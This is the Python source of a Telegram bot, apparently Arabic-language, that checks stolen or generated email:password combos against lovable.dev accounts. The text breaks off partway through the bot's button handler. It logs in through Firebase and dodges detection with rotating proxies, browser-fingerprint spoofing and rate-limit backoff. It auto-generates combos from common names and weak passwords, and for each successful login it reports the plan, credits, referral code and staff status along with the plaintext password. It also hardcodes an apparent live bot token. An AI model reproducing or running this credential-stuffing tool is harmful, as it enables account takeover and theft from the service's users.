# -*- coding: utf-8 -*-
# Lovable Checker Bot
# Dev: @S_V_S_1
# Channel: https://t.me/anankfg
import os, sys, time, threading, subprocess, asyncio, json, re, random, string, urllib.parse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
try:
    asyncio.get_event_loop()
except RuntimeError:
    asyncio.set_event_loop(asyncio.new_event_loop())
def _install(pkg, imp=None):
    if imp is None: imp = pkg.replace("-", "_").lower()
    try:
        __import__(imp); return True
    except ImportError:
        try:
            subprocess.check_call([sys.executable, "-m", "pip", "install", pkg, "-q", "--disable-pip-version-check"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return True
        except: return False
_install("pyTelegramBotAPI", "telebot")
_install("requests")
import telebot
from telebot.types import InlineKeyboardMarkup as TbMarkup, InlineKeyboardButton as TbButton
import requests
try:
    from curl_cffi import requests as cffi
    _HAVE_CFFI = True
except ImportError:
    import requests as cffi
    _HAVE_CFFI = False
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
BOT_TOKEN = os.environ.get("BOT_TOKEN", "7049002509:AAGdxYZoqI_PoZ5fGrNvk_IVAeoJ_hnknjM  ")
WELCOME_PHOTO = os.environ.get("WELCOME_PHOTO", "https://t.me/ALGprom/101")
SUPPORT_CHANNEL = "https://t.me/anankfg"
DEV_USERNAME = "oivxm"
FIREBASE_KEY = "AIzaSyBQNjlw9Vp4tP4VVeANzyPJnqbG2wLbYPw"
IDT = "https://identitytoolkit.googleapis.com/v1"
API = "https://api.lovable.dev"
WEB = "https://lovable.dev"
CFG = {"timeout":30,"retries":2,"retry_delay":1.5,"combo_delay":0.8,"rate_limit_delay":60,"fp_rotate":"session","impersonate":"chrome","fp_jitter":True,"staff_probe":True,"deep_enrich":True}
MAX_THREADS = 50
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)
E_ROCKET="5938028235043377686"
E_CHECK="5938109560249127910"
E_CROSS="5938302546014638461"
E_BACK="5938093595855688024"
E_USER="5938272154826052187"
E_ID="5938027397524754858"
E_INFO="5938167138580741203"
E_WARN="5938302546014638461"
E_TIME="5938398023137628324"
E_LINK="5936181055508713274"
E_STATS="5938517659451658781"
E_EYE="5938093595855688024"
E_BOT="5456343886110679237"
E_PHONE="5938072524746137114"
E_PREMIUM="5937997075055644696"
E_FIRE="5938264290740933445"
E_DEV="5938517659451658781"
E_CHAN="5938558852482994666"
E_SEARCH="5938483969728188084"
E_STAR="5938285890131465038"
E_SHIELD="5938098930205069821"
E_BOLT="5938264290740933445"
E_GROUP="5938558852482994666"
E_FOLDER="5938027397524754858"
E_DIAMOND="5938272154826052187"
E_MAIL="5936172706092290677"
E_HOME="5938027397524754858"
def fancy_bold(text):
    r=[]
    for ch in text:
        c=ord(ch)
        if 65<=c<=90: r.append(chr(0x1D670+c-65))
        elif 97<=c<=122: r.append(chr(0x1D68A+c-97))
        elif 48<=c<=57: r.append(chr(0x1D7F6+c-48))
        else: r.append(ch)
    return "".join(r)
def fancy_sans(text):
    r=[]
    for ch in text:
        c=ord(ch)
        if 65<=c<=90: r.append(chr(0x1D5D4+c-65))
        elif 97<=c<=122: r.append(chr(0x1D5EE+c-97))
        elif 48<=c<=57: r.append(chr(0x1D7EC+c-48))
        else: r.append(ch)
    return "".join(r)
def F(t): return fancy_sans(t)
_FP_LOCK=threading.Lock()
_FP_CURRENT=None
_FP_USED=[]
_FP_HITS=0
_FP_WARM={}
FP_POOL=["chrome","chrome110","chrome116","chrome119","edge99","edge101","safari15_5","safari17_0"]
def _known_targets():
    try:
        from curl_cffi.requests.impersonate import BrowserType
        return {str(getattr(v,"value",v)) for v in BrowserType}
    except Exception: return set()
def _warm_ok(imp):
    if imp in _FP_WARM: return _FP_WARM[imp]
    ok = imp in _known_targets() or imp in ("chrome","edge","safari","firefox")
    if ok and _HAVE_CFFI:
        try:
            s=cffi.Session(impersonate=imp,timeout=6); s.close()
        except Exception: ok=False
    _FP_WARM[imp]=ok
    return ok
def pick_fp(force_new=False,peek=False):
    global _FP_CURRENT,_FP_USED,_FP_HITS
    mode=CFG["fp_rotate"]
    with _FP_LOCK:
        if _FP_CURRENT is not None and not force_new and not peek:
            if mode=="fixed": return _FP_CURRENT
            if mode=="attempt" and _FP_HITS<=1:
                _FP_HITS+=1
                return _FP_CURRENT
        pool=[t for t in FP_POOL if _warm_ok(t)]
        if not pool: pool=["chrome"]
        if len(pool)>1 and _FP_USED: pool=[t for t in pool if t!=_FP_USED[-1]] or pool
        imp=random.choice(pool)
        headers={"accept-language":"en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7"}
        extra=None
        if CFG["fp_jitter"] and _HAVE_CFFI:
            try: extra={"tls_grease":random.choice([True,False]),"http2_no_priority":random.choice([True,False])}
            except: extra=None
        fp={"imp":imp,"headers":headers,"extra_fp":extra}
        if not peek:
            _FP_CURRENT=fp
            _FP_USED.append(imp)
            if len(_FP_USED)>40: _FP_USED.pop(0)
            _FP_HITS=1
        return fp
def rotate_fp():
    global _FP_CURRENT,_FP_HITS
    with _FP_LOCK:
        _FP_CURRENT=None
        _FP_HITS=0
user_states={}
STATS={"total":0,"paid":0,"free":0,"bad":0,"error":0,"mfa":0}
STATS_LOCK=threading.Lock()
AUTO_STOP={}
AUTO_RUNNING={}
_PROXY_POOL=[]
_PROXY_BAD=set()
_PROXY_COOL={}
_PROXY_LOCK=threading.Lock()
_INUSE=set()
_RLU=0.0
_RL_LOCK=threading.Lock()
_STOP=threading.Event()
def esc(t):
    if not t: return ""
    return str(t).replace("&","&amp;").replace("<","&lt;").replace(">","&gt;")
def human_time(iso):
    if not iso: return "-"
    try:
        s=str(iso).strip().replace("Z","+00:00")
        return datetime.fromisoformat(s).strftime("%b %d · %H:%M")
    except: return str(iso)
def plan_label(plan):
    if not plan: return "-"
    p=str(plan).lower()
    m=re.match(r"^(pro|biz|ktlo|scale|teams|legacy|enterprise|partner)_(\d+)$",p)
    if m: return f"{m.group(1).title()} {m.group(2)}"
    return p.title()
def is_paid(plan):
    if not plan: return False
    return str(plan).lower() not in ("free","inactive","")
def parse_proxy(line):
    line=line.strip()
    if not line or line.startswith("#"): return None
    if line.startswith(("http://","https://","socks4://","socks5://")): return line
    p=line.split(":")
    if len(p)==4: return f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
    if len(p)==2: return f"http://{p[0]}:{p[1]}"
    if "@" in line: return f"http://{line}"
    return None
def load_proxies(text):
    out=[]
    for ln in text.splitlines():
        p=parse_proxy(ln)
        if p: out.append(p)
    return list(dict.fromkeys(out))
def pick_proxy(exclude=None):
    if not _PROXY_POOL: return None
    now=time.time()
    with _PROXY_LOCK:
        avail=[p for p in _PROXY_POOL if p not in _PROXY_BAD and _PROXY_COOL.get(p,0)<=now]
        free=[p for p in avail if p not in _INUSE]
    if not free: free=avail
    if exclude and len(free)>1: free=[p for p in free if p!=exclude] or free
    p=random.choice(free) if free else None
    if p: _INUSE.add(p)
    return p
def rel_proxy(p):
    if p: _INUSE.discard(p)
def bad_proxy(p):
    if p: _PROXY_BAD.add(p)
def cool_proxy(p,secs=120):
    if p: _PROXY_COOL[p]=time.time()+secs
def rl_backoff(s):
    global _RLU
    with _RL_LOCK: _RLU=max(_RLU,time.time()+s)
def rl_wait():
    while not _STOP.is_set():
        with _RL_LOCK: gap=_RLU-time.time()
        if gap<=0: return
        if _STOP.wait(min(gap,1.0)): return
def build_session(proxy=None,fp=None):
    fp=fp or pick_fp()
    to=CFG["timeout"]
    imp=fp["imp"]
    s=None
    if _HAVE_CFFI:
        try:
            kw={"impersonate":imp,"timeout":to}
            if fp.get("extra_fp"): kw["extra_fp"]=fp["extra_fp"]
            s=cffi.Session(**kw)
        except Exception:
            try: s=cffi.Session(impersonate="chrome",timeout=to)
            except: s=cffi.Session(timeout=to)
    else: s=cffi.Session()
    s.verify=False
    s.headers.update(fp.get("headers",{}))
    s.headers["accept"]="application/json, text/plain, */*"
    s.headers["content-type"]="application/json"
    s.headers["origin"]=WEB
    s.headers["referer"]=f"{WEB}/"
    if proxy: s.proxies={"http":proxy,"https":proxy}
    return s
def _api_headers(extra=None):
    h={"accept":"application/json, text/plain, */*","content-type":"application/json","origin":WEB,"referer":f"{WEB}/","user-agent":"Mozilla/5.0 (Linux; Android 10; Infinix X657C) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36","x-client-git-sha":"84e4dc18c4c3ea81f4db3792727ac2e32b77521c","x-lov-platform":'{"platform":"web","version":"84e4dc18c4c3ea81f4db3792727ac2e32b77521c","clientCapabilities":["visual_explanation_v1"]}'}
    if extra: h.update(extra)
    return h
def pre_check(s,email):
    try:
        r=s.post(f"{API}/auth/check-auth-provider",json={"email":email},headers=_api_headers(),timeout=CFG["timeout"])
        if r.status_code==429: return None,"pre_429"
        if r.status_code!=200: return None,f"pre_{r.status_code}"
        j=r.json()
        return {"user_exists":j.get("user_exists"),"providers":j.get("providers") or [],"require_sso":j.get("require_sso")},None
    except Exception as e: return None,f"net_{type(e).__name__}"
def firebase_login(s,email,password):
    try:
        r=s.post(f"{IDT}/accounts:signInWithPassword",params={"key":FIREBASE_KEY},json={"returnSecureToken":True,"email":email,"password":password,"clientType":"CLIENT_TYPE_WEB"},headers=_api_headers(),timeout=CFG["timeout"])
        j=r.json()
        if r.status_code==200: return j,None
        err=((j.get("error") or {}).get("message") or "unknown")
        return None,err
    except Exception as e: return None,f"net_{type(e).__name__}"
def classify_fb(msg):
    m=(msg or "").upper()
    if any(k in m for k in ("INVALID_LOGIN_CREDENTIALS","INVALID_PASSWORD","EMAIL_NOT_FOUND","USER_NOT_FOUND")): return "bad","wrong_creds"
    if "USER_DISABLED" in m: return "exhausted","disabled"
    if "TOO_MANY_ATTEMPTS" in m: return "error","rate_limit"
    if "PASSWORD_LOGIN_DISABLED" in m: return "exhausted","password_disabled"
    if "MFA_REQUIRED" in m or "SECOND_FACTOR" in m or "TWO_FACTOR" in m: return "mfa","mfa_required"
    return "error","fb_"+(msg or "")[:40]
def api_get(s,token,path):
    try: return s.get(f"{API}{path}",headers=_api_headers({"authorization":f"Bearer {token}"}),timeout=CFG["timeout"])
    except: return None
def check_account(combo,proxy=None):
    if ":" not in combo: return {"status":"bad","reason":"malformed","email":combo,"password":"","query":combo}
    email,password=combo.split(":",1)
    email=email.strip().lower(); password=password.strip()
    r={"email":email,"password":password,"query":combo,"status":"unknown","reason":"","uid":None,"username":None,"display_name":None,"plan":None,"workspace_id":None,"credits":None,"credits_granted":None,"daily_remaining":None,"daily_limit":None,"cloud_remaining":None,"ai_remaining":None,"num_projects":0,"referral_code":None,"referral_count":0,"is_staff":None,"providers":[],"joined":None,"has_payment_method":False,"has_invoice":False,"out_of_cloud":False,"out_of_build":False,"out_of_chat":False,"credits_frozen":False,"mfa_factors":[]}
    fp=pick_fp(force_new=(CFG["fp_rotate"]=="attempt"))
    s=build_session(proxy,fp)
    try:
        pre,pre_err=pre_check(s,email)
        if pre:
            r["providers"]=pre.get("providers") or []
            if pre.get("user_exists") is False:
                r["status"]="bad"; r["reason"]="no_account"; return r
            if pre.get("require_sso"):
                r["status"]="oauth"; r["reason"]="sso_required"; return r
            if pre.get("providers") and "password" not in pre["providers"]:
                r["status"]="oauth"; r["reason"]="oauth_only:"+",".join(pre["providers"]); return r
        elif pre_err=="pre_429":
            r["status"]="error"; r["reason"]="rate_limit"; return r
        elif pre_err and pre_err.startswith("net_"):
            r["status"]="error"; r["reason"]=pre_err; return r
        fb,err=firebase_login(s,email,password)
        if fb is None:
            st,reason=classify_fb(err)
            r["status"]=st; r["reason"]=reason; return r
        if fb.get("mfaPendingCredential"):
            r["status"]="mfa"; r["uid"]=fb.get("localId"); return r
        token=fb.get("idToken"); r["uid"]=fb.get("localId")
        wr=api_get(s,token,"/user/workspaces")
        if wr is None: r["status"]="error"; r["reason"]="ws_net"; return r
        if wr.status_code==401: r["status"]="oauth"; r["reason"]="token_invalid"; return r
        if wr.status_code==429: r["status"]="error"; r["reason"]="ws_429"; return r
        if wr.status_code!=200: r["status"]="error"; r["reason"]=f"ws_{wr.status_code}"; return r
        ws_list=(wr.json().get("workspaces") or [])
        if not ws_list: r["status"]="error"; r["reason"]="empty_ws"; return r
        ws=ws_list[0]
        r["workspace_id"]=ws.get("id")
        r["plan"]=(ws.get("plan") or "unknown").lower()
        r["num_projects"]=ws.get("num_projects",0)
        r["referral_code"]=ws.get("short_referral_code")
        r["referral_count"]=ws.get("referral_count",0)
        r["joined"]=ws.get("created_at")
        pr=api_get(s,token,"/profile/@me")
        if pr and pr.status_code==200:
            p=pr.json()
            r["username"]=p.get("username")
            r["display_name"]=(p.get("attributes") or {}).get("display_name")
        cb=api_get(s,token,f"/workspaces/{r['workspace_id']}/credit-balance")
        if cb and cb.status_code==200:
            c=cb.json()
            r["credits"]=c.get("total_remaining")
            r["credits_granted"]=c.get("total_granted")
            r["daily_remaining"]=c.get("daily_remaining")
            r["daily_limit"]=c.get("daily_limit")
            r["cloud_remaining"]=c.get("cloud_remaining")
            r["ai_remaining"]=c.get("ai_remaining")
            r["out_of_cloud"]=bool(c.get("out_of_cloud_credits"))
            r["out_of_build"]=bool(c.get("out_of_build_credits"))
            r["out_of_chat"]=bool(c.get("out_of_chat_credits"))
            r["credits_frozen"]=bool(c.get("plan_credits_frozen"))
        if CFG["staff_probe"]:
            sr=api_get(s,token,"/admin/has-tailscale")
            if sr and sr.status_code==200: r["is_staff"]=True
            elif sr and sr.status_code==403: r["is_staff"]=False
        r["status"]="hit"
        return r
    finally:
        try: s.close()
        except: pass
def check_with_retries(combo):
    proxy=pick_proxy() if _PROXY_POOL else None
    attempts=CFG["retries"]+1
    last=None
    try:
        for a in range(attempts):
            if _STOP.is_set(): break
            if a>0:
                rotate_fp()
                np=pick_proxy(exclude=proxy)
                if np:
                    if proxy and proxy!=np: rel_proxy(proxy)
                    proxy=np
            try: r=check_account(combo,proxy)
            except Exception as e: r={"status":"error","reason":f"crash_{type(e).__name__}","email":combo.split(":",1)[0],"password":"","query":combo}
            last=r
            if r["status"] in ("hit","bad","oauth","mfa","exhausted"): break
            reason=r.get("reason") or ""
            is_last=(a==attempts-1)
            if reason=="rate_limit" or "too_many" in reason.lower() or reason in ("ws_429","pre_429"):
                if proxy: cool_proxy(proxy,300)
                rotate_fp()
                w=min(CFG["rate_limit_delay"]*(2**a),300)
                rl_backoff(w)
                if not proxy or is_last: break
                if _STOP.wait(w*(0.7+random.random()*0.6)): break
                continue
            if reason.startswith("net_") or reason.startswith("ws_") or reason.startswith("pre_") or reason=="empty_ws":
                if proxy:
                    bad_proxy(proxy); cool_proxy(proxy,30)
                if is_last: break
                if _STOP.wait(1.0+random.random()): break
                continue
            break
    finally:
        if proxy: rel_proxy(proxy)
    if last is None: last={"status":"error","reason":"no_result","email":combo.split(":",1)[0],"password":"","query":combo}
    return last
def get_kind(r):
    st=r.get("status")
    if st=="bad": return "bad"
    if st=="oauth": return "oauth"
    if st=="mfa": return "mfa"
    if st=="exhausted": return "exhausted"
    if st!="hit": return "error"
    if r.get("is_staff") is True: return "staff"
    if r.get("out_of_cloud") or r.get("out_of_build") or r.get("out_of_chat") or r.get("credits_frozen"): return "paid_exhausted" if is_paid(r.get("plan")) else "exhausted"
    if is_paid(r.get("plan")): return "paid"
    return "free"
NAMES=["ahmed","mohamed","ali","omar","khaled","sara","nour","youssef","karim","adam","john","david","michael","emma","sophia","mia","rana","lina","mona","hassan","hussein","amir","tarek","salma"]
PASSWORDS=["123456","123456789","password","qwerty","111111","123123","abc123","000000","iloveyou","admin","letmein","welcome","sunshine","princess","football","dragon","monkey","12345678","1234567","qwerty123","password1","123456a"]
def gen_combo():
    name=random.choice(NAMES)
    num=random.randint(1,9999)
    style=random.randint(0,3)
    if style==0: email=f"{name}{num}@gmail.com"
    elif style==1: email=f"{name}.{random.choice(NAMES)}{num}@gmail.com"
    elif style==2: email=f"{name}_{num}@{random.choice(['gmail.com','hotmail.com','yahoo.com'])}"
    else: email=f"{name}{''.join(random.choices(string.ascii_lowercase,k=3))}{num}@gmail.com"
    password=random.choice(PASSWORDS)
    return f"{email}:{password}"
def main_kb():
    kb=TbMarkup(row_width=1)
    kb.add(TbButton(fancy_bold("بدء الفحص"),callback_data="open_check_menu",style="success",icon_custom_emoji_id=E_SEARCH))
    kb.add(TbButton(fancy_bold("الإحصائيات"),callback_data="stats",style="primary",icon_custom_emoji_id=E_STATS))
    kb.row(TbButton(fancy_bold("المطور"),url=f"https://t.me/{DEV_USERNAME}",style="success",icon_custom_emoji_id=E_DEV),TbButton(fancy_bold("القناة"),url=SUPPORT_CHANNEL,style="success",icon_custom_emoji_id=E_CHAN))
    return kb
def check_menu_kb():
    kb=TbMarkup(row_width=1)
    kb.add(TbButton(fancy_bold("فحص تلقائي"),callback_data="auto_check",style="success",icon_custom_emoji_id=E_BOLT))
    kb.add(TbButton(fancy_bold("فحص فردي"),callback_data="single_check",style="success",icon_custom_emoji_id=E_SEARCH))
    kb.add(TbButton(fancy_bold("فحص ملف"),callback_data="file_check",style="primary",icon_custom_emoji_id=E_FOLDER))
    kb.add(TbButton(fancy_bold("إعداد البروكسي"),callback_data="proxy_menu",style="primary",icon_custom_emoji_id=E_SHIELD))
    kb.add(TbButton(fancy_bold("رجوع"),callback_data="back_start",style="danger",icon_custom_emoji_id=E_BACK))
    return kb
def proxy_menu_kb():
    kb=TbMarkup(row_width=1)
    kb.add(TbButton(fancy_bold("رفع البروكسيات"),callback_data="proxy_upload",style="success",icon_custom_emoji_id=E_LINK))
    kb.add(TbButton(fancy_bold("مسح البروكسيات"),callback_data="proxy_clear",style="danger",icon_custom_emoji_id=E_CROSS))
    kb.add(TbButton(fancy_bold("رجوع"),callback_data="open_check_menu",style="danger",icon_custom_emoji_id=E_BACK))
    return kb
def cancel_kb():
    kb=TbMarkup()
    kb.add(TbButton(fancy_bold("إلغاء"),callback_data="back_start",style="danger",icon_custom_emoji_id=E_BACK))
    return kb
def stop_auto_kb():
    kb=TbMarkup()
    kb.add(TbButton(fancy_bold("إيقاف الفحص"),callback_data="stop_auto",style="danger",icon_custom_emoji_id=E_CROSS))
    return kb
def stop_scan_kb():
    kb=TbMarkup()
    kb.add(TbButton(fancy_bold("إيقاف الفحص"),callback_data="stop_scan",style="danger",icon_custom_emoji_id=E_CROSS))
    return kb
def report_kb():
    kb=TbMarkup(row_width=1)
    kb.add(TbButton(fancy_bold("فحص جديد"),callback_data="open_check_menu",style="success",icon_custom_emoji_id=E_SEARCH))
    kb.add(TbButton(fancy_bold("القائمة الرئيسية"),callback_data="back_start",style="success",icon_custom_emoji_id=E_HOME))
    return kb
def stats_kb():
    kb=TbMarkup()
    kb.add(TbButton(fancy_bold("تحديث"),callback_data="stats",style="success",icon_custom_emoji_id=E_STATS))
    kb.add(TbButton(fancy_bold("رجوع"),callback_data="back_start",style="danger",icon_custom_emoji_id=E_BACK))
    return kb
def send_safe(chat_id,text,kb=None):
    try: return bot.send_message(chat_id,text,reply_markup=kb,disable_web_page_preview=True)
    except Exception as e:
        print(f"[!] send: {e}")
        try: return bot.send_message(chat_id,text,reply_markup=kb,parse_mode=None)
        except: return None
def edit_safe(chat_id,msg_id,text,kb=None):
    try:
        bot.edit_message_text(text,chat_id,msg_id,reply_markup=kb,disable_web_page_preview=True)
        return True
    except:
        try:
            bot.edit_message_caption(text,chat_id,msg_id,reply_markup=kb)
            return True
        except: return False
def send_photo_safe(chat_id,photo,caption,kb=None):
    try: return bot.send_photo(chat_id,photo,caption=caption,reply_markup=kb)
    except: return send_safe(chat_id,caption,kb)
def format_result(r):
    kind=get_kind(r)
    icons={"paid":(E_PREMIUM,"💎","حساب مدفوع"),"paid_exhausted":(E_WARN,"🥀","مدفوع (منتهي)"),"free":(E_CHECK,"🆓","حساب مجاني"),"staff":(E_STAR,"👑","STAFF ACCOUNT"),"mfa":(E_SHIELD,"🔑","يتطلب MFA"),"exhausted":(E_WARN,"⛔","منتهي"),"oauth":(E_LINK,"🔐","OAuth فقط"),"bad":(E_CROSS,"❌","بيانات خاطئة"),"error":(E_WARN,"⚠️","خطأ")}
    emo_id,emo_char,title=icons.get(kind,icons["error"])
    L=[f'<tg-emoji emoji-id="{emo_id}">{emo_char}</tg-emoji> <b>{F(title)}</b>',f"━━━━━━━━━━━━━━━━━━━━",f'<tg-emoji emoji-id="{E_MAIL}">📧</tg-emoji> <b>{F("الإيميل")}:</b> <code>{esc(r.get("email"))}</code>',f'<tg-emoji emoji-id="{E_SHIELD}">🔑</tg-emoji> <b>{F("كلمة المرور")}:</b> <code>{esc(r.get("password"))}</code>']
    if r.get("uid"): L.append(f'<tg-emoji emoji-id="{E_ID}">🆔</tg-emoji> <b>{F("المعرّف")}:</b> <code>{esc(r["uid"])}</code>')
    if r.get("username"): L.append(f'<tg-emoji emoji-id="{E_USER}">👤</tg-emoji> <b>{F("المستخدم")}:</b> @{esc(r["username"])}')
    if r.get("display_name"): L.append(f'<tg-emoji emoji-id="{E_USER}">📛</tg-emoji> <b>{F("الاسم")}:</b> {esc(r["display_name"])}')
    if r.get("status")=="hit":
        L.append("━━━━━━━━━━━━━━━━━━━━")
        if r.get("plan"): L.append(f'<tg-emoji emoji-id="{E_PREMIUM}">💼</tg-emoji> <b>{F("الخطة")}:</b> {esc(plan_label(r["plan"]))}')
        if r.get("credits") is not None: L.append(f'<tg-emoji emoji-id="{E_DIAMOND}">💰</tg-emoji> <b>{F("الكريديت")}:</b> {esc(r["credits"])}/{esc(r.get("credits_granted"))}')
        if r.get("daily_limit"): L.append(f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{F("اليومي")}:</b> {esc(r.get("daily_remaining"))}/{esc(r["daily_limit"])}')
        if r.get("cloud_remaining") is not None: L.append(f'<tg-emoji emoji-id="{E_STATS}">☁️</tg-emoji> <b>{F("السحابة")}:</b> {esc(r["cloud_remaining"])}')
        if r.get("ai_remaining") is not None: L.append(f'<tg-emoji emoji-id="{E_STATS}">🧠</tg-emoji> <b>{F("الذكاء")}:</b> {esc(r["ai_remaining"])}')
        if r.get("num_projects"): L.append(f'<tg-emoji emoji-id="{E_FOLDER}">📁</tg-emoji> <b>{F("المشاريع")}:</b> {esc(r["num_projects"])}')
        if r.get("referral_code"): L.append(f'<tg-emoji emoji-id="{E_LINK}">🎁</tg-emoji> <b>{F("الإحالة")}:</b> <code>{esc(r["referral_code"])}</code>')
        if r.get("joined"): L.append(f'<tg-emoji emoji-id="{E_TIME}">📅</tg-emoji> <b>{F("تاريخ الانضمام")}:</b> {esc(human_time(r["joined"]))}')
        if r.get("is_staff") is True: L.append(f'<tg-emoji emoji-id="{E_STAR}">👑</tg-emoji> <b>{F("حساب STAFF")}</b>')
    if r.get("reason") and kind in ("error","bad","oauth","exhausted"): L.append(f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> <b>{F("السبب")}:</b> {esc(r["reason"])}')
    L.append("━━━━━━━━━━━━━━━━━━━━")
    L.append(f'<tg-emoji emoji-id="{E_DEV}">👨‍💻</tg-emoji> <b>{F("المطور")}:</b> @{DEV_USERNAME}')
    L.append(f'<tg-emoji emoji-id="{E_CHAN}">📢</tg-emoji> <b>{F("القناة")}:</b> {esc(SUPPORT_CHANNEL)}')
    return "\n".join(L)
@bot.message_handler(commands=['start'])
def cmd_start(message):
    user_states.pop(message.from_user.id,None)
    welcome=(f'<tg-emoji emoji-id="{E_ROCKET}">🚀</tg-emoji> <b>{F("أهلاً")} {esc(message.from_user.first_name)}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_BOT}">🤖</tg-emoji> <b>{F("بوت فحص Lovable")}</b>\n\n'f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("افحص حسابات Lovable.dev فوراً")}\n\n'f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> {F("اضغط")} <b>{fancy_bold("بدء الفحص")}</b> {F("للبدء")}')
    send_photo_safe(message.chat.id,WELCOME_PHOTO,welcome,main_kb())
@bot.message_handler(commands=['help'])
def cmd_help(message):
    text=(f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> <b>{F("المساعدة")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> <b>{fancy_bold("فحص تلقائي")}</b> — {F("توليد وفحص تلقائي")}\n'f'<tg-emoji emoji-id="{E_SEARCH}">🔍</tg-emoji> <b>{fancy_bold("فحص فردي")}</b> — {F("فحص كومبو واحد")}\n'f'<tg-emoji emoji-id="{E_FOLDER}">📁</tg-emoji> <b>{fancy_bold("فحص ملف")}</b> — {F("رفع ملف كومبو")}\n'f'<tg-emoji emoji-id="{E_SHIELD}">🛡</tg-emoji> <b>{fancy_bold("إعداد البروكسي")}</b> — {F("رفع البروكسيات")}\n'f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{fancy_bold("الإحصائيات")}</b> — {F("عرض الإحصائيات")}')
    send_safe(message.chat.id,text,main_kb())
@bot.message_handler(commands=['cancel'])
def cmd_cancel(message):
    user_states.pop(message.from_user.id,None)
    if AUTO_RUNNING.get(message.chat.id):
        AUTO_STOP[message.chat.id]=True
        _STOP.set()
    send_safe(message.chat.id,f"✅ {F('تم الإلغاء')}",main_kb())
@bot.message_handler(commands=['proxy'])
def cmd_proxy(message):
    text=(f'<tg-emoji emoji-id="{E_SHIELD}">🛡</tg-emoji> <b>{F("إعداد البروكسي")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("الحالي")}: <code>{len(_PROXY_POOL)}</code>\n'f'{F("ارفع ملف .txt يحتوي البروكسيات")}\n'f'{F("الصيغة")}: <code>ip:port</code> {F("أو")} <code>user:pass@ip:port</code>')
    send_safe(message.chat.id,text,proxy_menu_kb())
def auto_check_worker(chat_id,count):
    AUTO_STOP[chat_id]=False
    AUTO_RUNNING[chat_id]=True
    _STOP.clear()
    ok_total=0
    paid_found=0
    msg=send_safe(chat_id,f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> <b>{F("بدأ الفحص التلقائي")}</b>\n'f'<b>{F("الهدف")}:</b> {count} {F("كومبو")}\n'f'<b>{F("البروكسيات")}:</b> {len(_PROXY_POOL)}',stop_auto_kb())
    start_time=time.time()
    for i in range(1,count+1):
        if AUTO_STOP.get(chat_id): break
        combo=gen_combo()
        try:
            rl_wait()
            r=check_with_retries(combo)
            kind=get_kind(r)
            with STATS_LOCK:
                STATS["total"]+=1
                if kind in ("paid","paid_exhausted","staff"):
                    STATS["paid"]+=1; paid_found+=1
                elif kind in STATS: STATS[kind]+=1
                else: STATS["error"]+=1
            ok_total+=1
            if kind in ("paid","staff","free","mfa"):
                send_safe(chat_id,format_result(r),report_kb())
                time.sleep(0.4)
            if i%10==0:
                elapsed=time.time()-start_time
                speed=i/elapsed if elapsed>0 else 0
                try:
                    bot.edit_message_text(f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> <b>{F("الفحص التلقائي يعمل")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("التقدم")}:</b> {i}/{count}\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> {paid_found}\n'f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{F("السرعة")}:</b> {speed:.2f}/s',chat_id,msg.message_id,reply_markup=stop_auto_kb(),parse_mode="HTML")
                except: pass
            time.sleep(CFG["combo_delay"]*(0.5+random.random()))
        except Exception as e: print(f"[auto] {e}")
    elapsed=time.time()-start_time
    AUTO_RUNNING[chat_id]=False
    send_safe(chat_id,f'<tg-emoji emoji-id="{E_CHECK}">✅</tg-emoji> <b>{F("انتهى الفحص التلقائي")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("تم فحص")}:</b> {ok_total}\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> {paid_found}\n'f'<tg-emoji emoji-id="{E_TIME}">⏰</tg-emoji> <b>{F("الوقت")}:</b> {elapsed:.1f}s',main_kb())
@bot.callback_query_handler(func=lambda c: True)
def cb_handler(call):
    try:
        uid=call.from_user.id
        chat_id=call.message.chat.id
        msg_id=call.message.message_id
        data=call.data
        bot.answer_callback_query(call.id)
        if data=="open_check_menu":
            user_states[uid]=None
            text=(f'<tg-emoji emoji-id="{E_SEARCH}">🔍</tg-emoji> <b>{F("قائمة الفحص")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("اختر نوع الفحص")}')
            edit_safe(chat_id,msg_id,text,check_menu_kb())
        elif data=="auto_check":
            user_states[uid]="auto_count"
            text=(f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> <b>{F("الفحص التلقائي")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("أرسل عدد الكومبو")}\n'f'{F("مثال")}: <code>50</code>')
            edit_safe(chat_id,msg_id,text,cancel_kb())
        elif data=="single_check":
            user_states[uid]="waiting_combo"
